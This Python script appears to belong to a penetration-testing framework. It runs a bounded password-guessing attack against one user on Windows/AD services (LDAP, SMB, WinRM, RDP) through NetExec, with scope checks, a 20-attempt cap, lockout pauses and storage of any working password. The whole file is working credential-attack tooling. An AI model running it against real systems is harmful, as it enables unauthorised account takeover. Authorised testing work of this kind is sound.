#!/usr/bin/env python3
"""Bounded, classified credential spray for Windows/AD services.

The spray tests one candidate per NetExec invocation, never puts a password in
argv, distinguishes authentication results from transport/parser failures, and
stores only redacted metadata in its checkpoint and JSONL log.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import time
from datetime import datetime
from pathlib import Path
from urllib.parse import urlsplit

SCRIPTS_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(SCRIPTS_DIR))
import ad_policy  # noqa: E402
import credentials as cred_mod  # noqa: E402
import cred_test  # noqa: E402
from campaign_lib import write_text_atomic  # noqa: E402

SPRAY_SCHEMES = ("ldap", "smb", "winrm", "rdp")
DEFAULT_PORTS = {"ldap": 389, "smb": 445, "winrm": 5985, "rdp": 3389}
MAX_ATTEMPTS_CAP = 20
STATE_REL = "logs/cred-spray-state.json"
LOG_REL = "logs/cred-spray.jsonl"
EXIT_OK = 0
EXIT_EXHAUSTED = 2
EXIT_PAUSE = 3
EXIT_SCOPE = 4
EXIT_SETUP = 5


def _now_iso() -> str:
    return datetime.now().astimezone().isoformat(timespec="seconds")


def _env_number(name: str, default: float) -> float:
    try:
        return float(os.environ.get(name, str(default)) or default)
    except ValueError:
        return float(default)


def _parse_service(service: str, port_override: int | None) -> dict:
    raw = str(service or "").strip()
    if "://" not in raw:
        raw = "ldap://" + raw
    parts = urlsplit(raw)
    scheme = parts.scheme.lower()
    host = parts.hostname or ""
    if scheme not in SPRAY_SCHEMES:
        raise ValueError(
            f"servicio no soportado: {scheme} (permitidos: {', '.join(SPRAY_SCHEMES)})"
        )
    if not host:
        raise ValueError("service sin host")
    port = int(port_override or parts.port or DEFAULT_PORTS[scheme])
    if not 1 <= port <= 65535:
        raise ValueError("puerto fuera de rango")
    return {
        "scheme": scheme,
        "host": host,
        "port": port,
        "label": f"{scheme}://{host}:{port}",
    }


def _read_candidates(path: Path) -> tuple[list[str], bytes]:
    raw = path.read_bytes()
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise ValueError("password-file no es UTF-8") from exc
    candidates = [line for line in text.splitlines() if line != ""]
    return candidates, raw


def _write_temp_secret(campaign: Path, prefix: str, content: str) -> str:
    logs = Path(campaign) / "logs"
    logs.mkdir(parents=True, exist_ok=True)
    fd, path = tempfile.mkstemp(dir=str(logs), prefix=prefix)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(content)
        os.chmod(path, 0o600)
    except Exception:
        try:
            os.unlink(path)
        except OSError:
            pass
        raise
    return path


def _append_log(campaign: Path, entry: dict) -> None:
    path = Path(campaign) / LOG_REL
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(entry, ensure_ascii=False) + "\n")
    os.chmod(path, 0o600)


def _save_state(campaign: Path, state: dict) -> None:
    path = Path(campaign) / STATE_REL
    path.parent.mkdir(parents=True, exist_ok=True)
    write_text_atomic(path, json.dumps(state, ensure_ascii=False, indent=2) + "\n")
    os.chmod(path, 0o600)


def _load_state(campaign: Path) -> dict | None:
    path = Path(campaign) / STATE_REL
    if not path.exists():
        return None
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError, json.JSONDecodeError) as exc:
        raise ValueError(f"checkpoint inválido: {path}") from exc
    if not isinstance(data, dict):
        raise ValueError(f"checkpoint inválido: {path}")
    return data


def _initial_state(
    parsed: dict,
    args: argparse.Namespace,
    candidate_count: int,
    digest: str,
    secure_file: bool,
) -> dict:
    return {
        "version": 1,
        "service": parsed["label"],
        "user": args.user,
        "domain": args.domain or "",
        "local_auth": bool(args.local_auth),
        "password_file": str(args.password_file),
        "password_file_sha256": digest,
        "password_file_secure": secure_file,
        "total": candidate_count,
        "next_index": 0,
        "attempts": 0,
        "network_errors": 0,
        "reason": "",
        "credential_id": "",
        "updated_at": _now_iso(),
    }


def _validate_resume(
    state: dict,
    parsed: dict,
    args: argparse.Namespace,
    digest: str,
) -> None:
    expected = {
        "service": parsed["label"],
        "user": args.user,
        "domain": args.domain or "",
        "local_auth": bool(args.local_auth),
        "password_file_sha256": digest,
    }
    for key, value in expected.items():
        if state.get(key) != value:
            raise ValueError(
                f"checkpoint no coincide con {key}: usá la misma entrada o iniciá sin --resume"
            )
    if not isinstance(state.get("next_index"), int) or state["next_index"] < 0:
        raise ValueError("checkpoint con next_index inválido")
    if not isinstance(state.get("attempts"), int) or state["attempts"] < 0:
        raise ValueError("checkpoint con attempts inválido")


def _spray_limits(
    campaign: Path,
    delay_ms: int | None,
    accept_manual_lockout: bool,
) -> dict:
    env_fail = int(_env_number("TALOS_CRED_FAIL_PAUSE", 3))
    env_pause = float(_env_number("TALOS_CRED_PAUSE_S", 300))
    env_interval = max(0.0, _env_number("TALOS_CRED_MIN_INTERVAL", 5))
    policy = ad_policy.load_policy(campaign)
    manual_unlock_block = False
    max_fails = 0
    pause = 0.0
    source = "gate-only"
    if policy:
        if policy.get("manual_unlock"):
            if accept_manual_lockout:
                max_fails = max(1, env_fail)
                pause = env_pause
                source = "manual-override"
            else:
                manual_unlock_block = True
                source = "ad_policy_manual_unlock"
        elif policy.get("no_lockout_configured"):
            source = "ad_policy_no_lockout"
        else:
            combined = ad_policy.combine_limits(
                env_fail, int(env_pause), int(env_interval), policy
            )
            max_fails = int(combined.get("fail_pause", env_fail))
            pause = float(combined.get("pause_s", env_pause))
            source = str(combined.get("source", "ad_policy"))
    delay_s = (
        max(0.0, float(delay_ms) / 1000.0)
        if delay_ms is not None
        else max(0.0, env_interval)
    )
    return {
        "max_fails": max_fails,
        "pause_s": pause,
        "delay_s": delay_s,
        "manual_unlock_block": manual_unlock_block,
        "source": source,
    }


def _run_nxc(
    campaign: Path,
    nxc_path: str,
    parsed: dict,
    args: argparse.Namespace,
    candidate: str,
) -> dict:
    password_file = ""
    argv = [
        nxc_path,
        parsed["scheme"],
        parsed["host"],
        "-u",
        args.user,
        "-p",
        "",
        "--no-progress",
    ]
    if parsed["port"] != DEFAULT_PORTS[parsed["scheme"]]:
        argv += ["--port", str(parsed["port"])]
    if args.local_auth:
        argv.append("--local-auth")
    elif args.domain:
        argv += ["-d", args.domain]
    timed_out = False
    rc = 124
    classification = "TRANSPORT_ERROR"
    try:
        password_file = _write_temp_secret(
            campaign, ".nxc-spray-", candidate
        )
        argv[argv.index("-p") + 1] = password_file
        env = cred_test.clean_env_for_target_tools()
        try:
            proc = subprocess.run(
                argv,
                env=env,
                stdin=subprocess.DEVNULL,
                capture_output=True,
                text=True,
                timeout=max(1.0, float(args.timeout)),
                start_new_session=True,
            )
            rc = proc.returncode
            stdout = proc.stdout or ""
            stderr = proc.stderr or ""
        except subprocess.TimeoutExpired:
            timed_out = True
            rc = 124
            stdout = ""
            stderr = ""
    finally:
        if password_file:
            try:
                os.unlink(password_file)
            except OSError:
                pass
    if timed_out:
        classification = "TRANSPORT_ERROR"
    else:
        kind = cred_test.classify_nxc_output(stdout, stderr)
        classification = {
            "success": "AUTH_OK",
            "auth_failed": "AUTH_FAIL",
            "account_locked": "ACCOUNT_LOCKED",
            "network_error": "TRANSPORT_ERROR",
            "unknown": "PROTOCOL_ERROR",
        }.get(kind, "PROTOCOL_ERROR")
    return {
        "classification": classification,
        "rc": rc,
        "timed_out": timed_out,
        "error": "timeout" if timed_out else "",
    }


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(prog="cred_spray.py")
    parser.add_argument("--campaign", default=".")
    parser.add_argument("--service", required=True)
    parser.add_argument("--user", required=True)
    parser.add_argument("--password-file", required=True)
    parser.add_argument("--max-attempts", type=int, default=MAX_ATTEMPTS_CAP)
    parser.add_argument("--max-network-errors", type=int, default=0)
    parser.add_argument("--domain", default=None)
    parser.add_argument("--local-auth", action="store_true", default=False)
    parser.add_argument("--port", type=int, default=None)
    parser.add_argument("--timeout", type=float, default=15)
    parser.add_argument("--delay-ms", type=int, default=None)
    parser.add_argument("--resume", action="store_true", default=False)
    parser.add_argument("--json", action="store_true", dest="as_json")
    parser.add_argument("--fact", default="cred_spray")
    parser.add_argument(
        "--i-accept-manual-lockout-risk",
        action="store_true",
        default=False,
        dest="accept_manual_lockout",
    )
    return parser


def _error(message: str, args: argparse.Namespace, code: int) -> int:
    print(f"ERROR: {message}", file=sys.stderr)
    if getattr(args, "as_json", False):
        print(
            json.dumps(
                {"ok": False, "classification": "SETUP_ERROR", "error": message, "exit_code": code},
                ensure_ascii=False,
            )
        )
    return code


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    if args.max_attempts < 1 or args.max_attempts > MAX_ATTEMPTS_CAP:
        return _error(
            f"--max-attempts debe estar entre 1 y {MAX_ATTEMPTS_CAP}; "
            "un spray mayor requiere gate y no se amplía desde este script",
            args,
            EXIT_SETUP,
        )
    if args.max_network_errors < 0:
        return _error("--max-network-errors debe ser >= 0", args, EXIT_SETUP)
    if args.delay_ms is not None and args.delay_ms < 0:
        return _error("--delay-ms debe ser >= 0", args, EXIT_SETUP)
    if args.timeout <= 0:
        return _error("--timeout debe ser > 0", args, EXIT_SETUP)
    if args.local_auth and args.domain:
        return _error("--local-auth y --domain son excluyentes", args, EXIT_SETUP)
    campaign = Path(args.campaign).resolve()
    if not campaign.is_dir():
        return _error(f"campaña inexistente: {campaign}", args, EXIT_SETUP)
    try:
        parsed = _parse_service(args.service, args.port)
    except ValueError as exc:
        return _error(str(exc), args, EXIT_SETUP)
    allowed, reason = cred_test.service_host_allowed(campaign, parsed["host"])
    if not allowed:
        return _error("scope_blocked: " + reason, args, EXIT_SCOPE)
    password_path = Path(args.password_file)
    if not password_path.is_file():
        return _error(f"no existe password-file: {password_path}", args, EXIT_SETUP)
    try:
        candidates, raw = _read_candidates(password_path)
    except (OSError, ValueError) as exc:
        return _error(str(exc), args, EXIT_SETUP)
    if not candidates:
        return _error("password-file sin candidatos", args, EXIT_EXHAUSTED)
    mode = stat.S_IMODE(password_path.stat().st_mode)
    secure_file = (mode & 0o077) == 0
    if not secure_file:
        print(
            "AVISO: password-file no tiene permisos 0600; usalo desde "
            "loot/secrets o restringilo antes de continuar",
            file=sys.stderr,
        )
    nxc_path = shutil.which("nxc")
    if not nxc_path:
        return _error("nxc no disponible (instalar --pack win)", args, EXIT_SETUP)
    digest = hashlib.sha256(raw).hexdigest()
    state = None
    if args.resume:
        try:
            state = _load_state(campaign)
            if state is not None:
                _validate_resume(state, parsed, args, digest)
        except ValueError as exc:
            return _error(str(exc), args, EXIT_SETUP)
    if state is None:
        state = _initial_state(parsed, args, len(candidates), digest, secure_file)
    limits = _spray_limits(campaign, args.delay_ms, args.accept_manual_lockout)
    if limits["source"] == "gate-only":
        print(
            "AVISO: sin logs/ad-policy.json; no se aplica cooldown por fallos AD "
            "(el tope de 20 intentos sigue vigente)",
            file=sys.stderr,
        )
    if limits["manual_unlock_block"]:
        state["reason"] = "ACCOUNT_LOCKED: política con desbloqueo manual"
        _save_state(campaign, state)
        payload = {
            "ok": False,
            "service": parsed["label"],
            "user": args.user,
            "classification": "ACCOUNT_LOCKED",
            "reason": state["reason"],
            "checkpoint": STATE_REL,
            "exit_code": EXIT_PAUSE,
        }
        print(json.dumps(payload, ensure_ascii=False) if args.as_json else state["reason"])
        return EXIT_PAUSE
    events: list[dict] = []
    attempted_this_run = False
    classification = ""
    while True:
        index = int(state["next_index"])
        if index >= len(candidates):
            state["reason"] = "EXHAUSTED"
            _save_state(campaign, state)
            break
        if state["attempts"] >= args.max_attempts:
            state["reason"] = "MAX_ATTEMPTS"
            _save_state(campaign, state)
            break
        if limits["delay_s"] > 0 and (
            attempted_this_run or (args.resume and state["attempts"] > 0)
        ):
            time.sleep(limits["delay_s"])
        can, why = cred_mod.can_try(
            campaign,
            principal=args.user,
            service=parsed["label"],
            cred_id=None,
            min_interval_s=0,
            max_consecutive_fails=limits["max_fails"],
            pause_s=limits["pause_s"],
        )
        if not can:
            state["reason"] = "LOCKOUT_GUARD: " + why
            _save_state(campaign, state)
            classification = "ACCOUNT_LOCKED"
            break
        attempted_this_run = True
        result = _run_nxc(campaign, nxc_path, parsed, args, candidates[index])
        classification = result["classification"]
        event = {
            "ts": _now_iso(),
            "service": parsed["label"],
            "user": args.user,
            "index": index,
            "classification": classification,
            "rc": result["rc"],
            "timed_out": result["timed_out"],
        }
        if classification == "AUTH_OK":
            state["next_index"] = index + 1
            state["attempts"] += 1
            state["network_errors"] = 0
            state["reason"] = "AUTH_OK"
            try:
                cred_id = cred_mod.add_credential(
                    campaign,
                    "password",
                    args.user,
                    candidates[index],
                    f"cred_spray:{parsed['label']}",
                )
                cred_mod.record_result(
                    campaign, cred_id, parsed["label"], True, args.fact or "cred_spray"
                )
            except Exception as exc:  # noqa: BLE001
                state["reason"] = "AUTH_OK_LEDGER_ERROR"
                _save_state(campaign, state)
                return _error(
                    f"AUTH_OK pero no se pudo registrar la credencial: {exc}",
                    args,
                    EXIT_SETUP,
                )
            cred_mod.record_attempt(
                campaign,
                principal=args.user,
                service=parsed["label"],
                ok=True,
                cred_id=cred_id,
                fact_id=args.fact or "cred_spray",
            )
            state["credential_id"] = cred_id
            event["credential_id"] = cred_id
            _append_log(campaign, event)
            events.append(event)
            _save_state(campaign, state)
            if not args.as_json:
                print(
                    f"AUTH_OK index={index} attempt={state['attempts']}/"
                    f"{args.max_attempts} credential={cred_id}"
                )
            break
        if classification == "AUTH_FAIL":
            state["next_index"] = index + 1
            state["attempts"] += 1
            state["network_errors"] = 0
            state["reason"] = "AUTH_FAIL"
            cred_mod.record_attempt(
                campaign,
                principal=args.user,
                service=parsed["label"],
                ok=False,
                fact_id=args.fact or "cred_spray",
            )
            _append_log(campaign, event)
            events.append(event)
            _save_state(campaign, state)
            if not args.as_json:
                print(
                    f"AUTH_FAIL index={index} attempt={state['attempts']}/"
                    f"{args.max_attempts}"
                )
            continue
        if classification == "TRANSPORT_ERROR":
            state["network_errors"] = int(state.get("network_errors", 0)) + 1
            state["reason"] = "TRANSPORT_ERROR"
            _append_log(campaign, event)
            events.append(event)
            if state["network_errors"] > args.max_network_errors:
                _save_state(campaign, state)
                if not args.as_json:
                    print(
                        "TRANSPORT_ERROR index="
                        f"{index} network_errors={state['network_errors']}"
                    )
                break
            _save_state(campaign, state)
            if not args.as_json:
                print(
                    "TRANSPORT_ERROR index="
                    f"{index} network_errors={state['network_errors']} (reintentando)"
                )
            continue
        state["reason"] = classification
        _append_log(campaign, event)
        events.append(event)
        _save_state(campaign, state)
        if not args.as_json:
            print(f"{classification} index={index}")
        break
    if state.get("reason") == "AUTH_OK":
        code = EXIT_OK
    elif state.get("reason") == "EXHAUSTED" or state.get("reason") == "MAX_ATTEMPTS":
        code = EXIT_EXHAUSTED
    else:
        code = EXIT_PAUSE
    if not args.as_json:
        print(
            f"cred_spray: {state.get('reason') or classification} "
            f"attempts={state.get('attempts', 0)}/{args.max_attempts} "
            f"next_index={state.get('next_index', 0)} exit={code}"
        )
    else:
        payload = {
            "ok": code == EXIT_OK,
            "service": parsed["label"],
            "user": args.user,
            "classification": classification,
            "reason": state.get("reason", ""),
            "attempts": state.get("attempts", 0),
            "max_attempts": args.max_attempts,
            "next_index": state.get("next_index", 0),
            "total": len(candidates),
            "network_errors": state.get("network_errors", 0),
            "credential_id": state.get("credential_id", ""),
            "checkpoint": STATE_REL,
            "password_file_secure": secure_file,
            "policy_source": limits["source"],
            "events": events,
            "exit_code": code,
        }
        print(json.dumps(payload, ensure_ascii=False))
    return code


if __name__ == "__main__":
    raise SystemExit(main())
